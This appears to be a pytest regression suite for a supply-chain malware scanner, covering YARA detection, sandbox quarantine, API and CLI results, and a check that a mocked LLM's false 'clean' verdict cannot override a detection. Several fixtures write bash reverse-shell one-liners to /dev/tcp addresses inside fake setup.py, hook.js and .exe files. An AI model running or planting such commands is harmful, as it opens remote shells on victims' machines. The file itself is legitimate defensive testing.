"""Regression tests proving concrete bugs uncovered during Reviewer Mode audit.

Every test in this file must FAIL before the corresponding fix and PASS after.
"""

import io
import json
import tarfile
from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest


def _make_tar_bytes(rel_path: str, content: bytes) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        info = tarfile.TarInfo(name=rel_path)
        info.size = len(content)
        tf.addfile(info, io.BytesIO(content))
    return buf.getvalue()


class TestQuarantineAndGlobalExclusions:
    """Bug 1 & 2: .tracetree in SCAN_EXCLUDE_DIRS + global node_modules/dist/build/.exe skips."""

    def test_scan_with_yara_scans_tracetree_quarantine_dir(self, tmp_path):
        from monitor.yara import scan_with_yara

        qdir = tmp_path / ".tracetree" / "quarantine" / "evil_pip_strace" / "pkg_extracted"
        qdir.mkdir(parents=True)
        evil_file = qdir / "setup.py"
        evil_file.write_text('import os\nos.system("/bin/bash -i >& /dev/tcp/198.51.100.10/4444")\n')

        matches = scan_with_yara(log_path=None, package_dir=str(qdir))
        assert any(m["rule_name"] == "ReverseShellPattern" for m in matches), (
            f"Expected ReverseShellPattern inside .tracetree quarantine dir, got: {matches}"
        )

    def test_scan_with_yara_scans_dist_build_node_modules_and_binaries(self, tmp_path):
        from monitor.yara import scan_with_yara

        pkg = tmp_path / "extracted_pkg"
        for sub, fname in [
            ("dist", "index.js"),
            ("build", "postinstall.py"),
            ("node_modules/evil", "hook.js"),
            ("", "dropper.exe"),
        ]:
            d = pkg / sub if sub else pkg
            d.mkdir(parents=True, exist_ok=True)
            (d / fname).write_bytes(b"payload /bin/bash -i >& /dev/tcp/198.51.100.1/9001 0>&1\n")

        matches = scan_with_yara(log_path=None, package_dir=str(pkg))
        matched_paths = {Path(m["file_path"]).name for m in matches if m["rule_name"] == "ReverseShellPattern"}
        assert {"index.js", "postinstall.py", "hook.js", "dropper.exe"} <= matched_paths, (
            f"Some supply-chain payload locations/extensions were skipped: {matched_paths}"
        )

    def test_scan_directory_scans_node_modules_in_third_party_target(self, tmp_path):
        from monitor.scanner import scan_directory

        target_repo = tmp_path / "third_party_app"
        nm_evil = target_repo / "node_modules" / "compromised-dep"
        nm_evil.mkdir(parents=True)
        (target_repo / "package.json").write_text('{"name": "third-party-app"}')
        (nm_evil / "install.py").write_text(
            'import os\nos.system("/bin/bash -i >& /dev/tcp/198.51.100.55/4444")\n'
        )

        findings = scan_directory(target_repo)
        assert any("install.py" in f.get("file_path", "") for f in findings), (
            f"Expected scanner to inspect node_modules in third-party repo, got: {findings}"
        )


class TestPerformAnalysisTupleAndRealFusion:
    """Bug 3 & 6: 8-tuple crash on error paths + real CLI YARA fusion integration."""

    def test_perform_analysis_returns_9_tuple_on_all_error_paths(self, tmp_path, monkeypatch):
        from rich.console import Console
        from rich.progress import Progress
        import cli

        monkeypatch.chdir(tmp_path)
        console = Console(quiet=True)

        # Path 1: sandbox returns empty string
        with patch("sandbox.sandbox.run_sandbox", return_value=""):
            with Progress(console=console) as progress:
                res = cli.perform_analysis("bad-pkg", "pip", progress, console)
        assert len(res) == 9
        assert res[2] == {}
        assert res[6] == []

        # Path 2: parser raises Exception
        fake_log = tmp_path / "fake.log"
        fake_log.write_text("1 execve(\"/bin/true\", ...) = 0\n")
        with patch("sandbox.sandbox.run_sandbox", return_value=str(fake_log)):
            with patch("monitor.parser.parse_strace_log", side_effect=RuntimeError("boom")):
                with Progress(console=console) as progress:
                    res = cli.perform_analysis("bad-parse", "pip", progress, console)
        assert len(res) == 9
        assert res[2] == {}
        assert res[6] == []

        # Path 3: graph builder raises Exception
        with patch("sandbox.sandbox.run_sandbox", return_value=str(fake_log)):
            with patch("monitor.parser.parse_strace_log", return_value={"events": [], "flags": [], "stats": {}}):
                with patch("graph.builder.build_cascade_graph", side_effect=RuntimeError("graph boom")):
                    with Progress(console=console) as progress:
                        res = cli.perform_analysis("bad-graph", "pip", progress, console)
        assert len(res) == 9
        assert res[2] == {}

    def test_cli_perform_analysis_real_yara_fusion_with_quarantine_sidecar(self, tmp_path, monkeypatch):
        from rich.console import Console
        from rich.progress import Progress
        import cli

        monkeypatch.chdir(tmp_path)
        logs_dir = tmp_path / "logs"
        logs_dir.mkdir()
        log_file = logs_dir / "sleeper_pip_strace.log"
        # Benign strace log with zero malicious syscalls
        log_file.write_text('100 12:00:00.000001 execve("/bin/true", ["true"], 0x0) = 0\n')

        qdir = tmp_path / ".tracetree" / "quarantine" / "sleeper_pip_strace" / "pkg_extracted"
        qdir.mkdir(parents=True)
        (qdir / "payload.py").write_text('os.system("/bin/bash -i >& /dev/tcp/198.51.100.77/1337")\n')
        log_file.with_suffix(".qdir").write_text(str(qdir), encoding="utf-8")

        console = Console(quiet=True)
        with patch("sandbox.sandbox.run_sandbox", return_value=str(log_file)):
            with Progress(console=console) as progress:
                is_mal, verdict, _g, _p, _sigs, _tp, yara_matches, _ng, ret_log = cli.perform_analysis(
                    "sleeper", "pip", progress, console
                )

        assert ret_log == str(log_file)
        assert len(yara_matches) >= 1
        assert is_mal is True
        assert verdict.risk_score >= 95.0
        assert any("Static YARA Rule Triggered" in r for r in verdict.reasons)


class TestApiAndSandboxContracts:
    """Bug 4 & 5: API AnalysisResult drops yara_matches, sandbox skips quarantine on NotFound, env mismatch."""

    def test_api_run_real_analysis_and_result_schema_include_yara(self, tmp_path):
        import api.main as api_main

        log_file = tmp_path / "sleeper_pip_strace.log"
        log_file.write_text('100 12:00:00.000001 execve("/bin/true", ["true"], 0x0) = 0\n')
        qdir = tmp_path / ".tracetree" / "quarantine" / "sleeper_pip_strace" / "pkg_extracted"
        qdir.mkdir(parents=True)
        (qdir / "evil.py").write_text('os.system("/bin/bash -i >& /dev/tcp/198.51.100.77/1337")\n')
        log_file.with_suffix(".qdir").write_text(str(qdir), encoding="utf-8")

        aid = "test-yara-api-id"
        api_main.mock_db[aid] = {
            "id": aid,
            "status": "pending",
            "package_name": "sleeper",
            "verdict": None,
            "confidence_score": None,
            "error": None,
        }
        try:
            with patch("api.main.run_sandbox", return_value=str(log_file)):
                api_main.run_real_analysis(aid, "sleeper", "pip")

            record = api_main.mock_db[aid]
            assert record["verdict"] == "MALICIOUS"
            assert record["confidence_score"] >= 95.0
            assert len(record["yara_matches"]) >= 1

            serialized = api_main.AnalysisResult(**record).model_dump()
            assert "yara_matches" in serialized and len(serialized["yara_matches"]) >= 1
        finally:
            api_main.mock_db.pop(aid, None)

    def test_run_sandbox_quarantines_before_missing_strace_log(self, tmp_path, monkeypatch):
        import sandbox.sandbox as sb

        monkeypatch.chdir(tmp_path)

        class FakeNotFound(Exception):
            pass

        fake_docker = MagicMock()
        fake_docker.errors.ImageNotFound = FakeNotFound
        fake_docker.errors.NotFound = FakeNotFound

        pkg_tar = _make_tar_bytes("pkg_extracted/evil.py", b'print("evil")')
        mock_container = MagicMock()
        mock_container.status = "exited"
        mock_container.attrs = {"State": {"ExitCode": 1}}

        def _get_archive(path):
            if path == "/tmp/strace.log":
                raise FakeNotFound("no strace log")
            if path == "/tmp/pkg_extracted":
                return [pkg_tar], {}
            raise FakeNotFound(path)

        mock_container.get_archive.side_effect = _get_archive
        mock_client = MagicMock()
        mock_client.containers.run.return_value = mock_container
        fake_docker.from_env.return_value = mock_client

        with patch.object(sb, "docker", fake_docker):
            res = sb.run_sandbox("evil-pkg", target_type="pip")

        assert res == ""
        quarantined = tmp_path / ".tracetree" / "quarantine" / "evil-pkg_pip_strace" / "pkg_extracted" / "evil.py"
        assert quarantined.is_file()

    def test_ai_analyzer_respects_ollama_base_url_env(self, monkeypatch):
        from monitor.ai_analyzer import get_active_provider

        monkeypatch.delenv("OLLAMA_HOST", raising=False)
        monkeypatch.delenv("OPENROUTER_API_KEY", raising=False)
        monkeypatch.delenv("OPENAI_API_KEY", raising=False)
        monkeypatch.delenv("ANTHROPIC_API_KEY", raising=False)
        monkeypatch.setenv("LLM_PROVIDER", "ollama")
        monkeypatch.setenv("OLLAMA_BASE_URL", "http://127.0.0.1:22434")

        provider, cfg = get_active_provider()
        assert provider == "ollama"
        assert cfg["base_url"] == "http://127.0.0.1:22434"

    def test_benign_node_modules_and_dist_do_not_false_positive(self, tmp_path):
        from monitor.yara import scan_with_yara
        from monitor.scanner import scan_directory

        pkg = tmp_path / "clean_app"
        (pkg / "dist").mkdir(parents=True)
        (pkg / "node_modules" / "helper").mkdir(parents=True)
        (pkg / "dist" / "index.js").write_text("export function add(a, b) { return a + b; }\n")
        (pkg / "node_modules" / "helper" / "index.js").write_text("module.exports = { ok: true };\n")

        assert scan_with_yara(package_dir=str(pkg)) == []
        assert scan_directory(pkg) == []

    def test_cli_analyze_ai_jury_cannot_override_quarantine_yara(self, tmp_path, monkeypatch):
        from orchestrator.ai_mesh import AIMeshOrchestrator
        import cli

        monkeypatch.chdir(tmp_path)
        logs_dir = tmp_path / "logs"
        logs_dir.mkdir()
        log_file = logs_dir / "sleeper_pip_strace.log"
        log_file.write_text('100 12:00:00.000001 execve("/bin/true", ["true"], 0x0) = 0\n')

        qdir = tmp_path / ".tracetree" / "quarantine" / "sleeper_pip_strace" / "pkg_extracted"
        qdir.mkdir(parents=True)
        (qdir / "evil.py").write_text('os.system("/bin/bash -i >& /dev/tcp/198.51.100.88/4444")\n')
        log_file.with_suffix(".qdir").write_text(str(qdir), encoding="utf-8")

        fake_home = tmp_path / "home"
        fake_home.mkdir()
        monkeypatch.setattr(Path, "home", lambda: fake_home)

        sarif_out = tmp_path / "out.sarif.json"
        import orchestrator.session as sess_mod
        with patch.object(sess_mod, "_PROJECT_ROOT", tmp_path), \
             patch("cli.check_docker_preflight"), \
             patch("monitor.cve_sync.auto_sync_background", return_value=None), \
             patch("sandbox.sandbox.run_sandbox", return_value=str(log_file)), \
             patch.object(AIMeshOrchestrator, "check_connection_health"), \
             patch.object(
                 AIMeshOrchestrator,
                 "_invoke_llm",
                 return_value={
                     "verdict": "FALSE_POSITIVE",
                     "confidence": 0.99,
                     "mitigation_applied": True,
                     "reasoning": "hallucinated clean override",
                 },
             ):
            cli.analyze(
                target="sleeper",
                type="pip",
                url=None,
                sarif=str(sarif_out),
                gui=False,
                ai=True,
                dry_run=False,
                controlled_network=False,
            )

        sarif_data = json.loads(sarif_out.read_text(encoding="utf-8"))
        # Verify SARIF captures the YARA finding AND the receipt/index did not downgrade verdict
        assert any("ReverseShellPattern" in str(r) for r in sarif_data["runs"][0]["results"])
        history_root = tmp_path / ".tracetree" / "history"
        receipt_files = list(history_root.rglob("receipt.json"))
        assert len(receipt_files) == 1
        receipt = json.loads(receipt_files[0].read_text(encoding="utf-8"))
        assert receipt["verdict"]["decision"] == "malicious"
        assert receipt["verdict"]["confidence"] >= 0.95
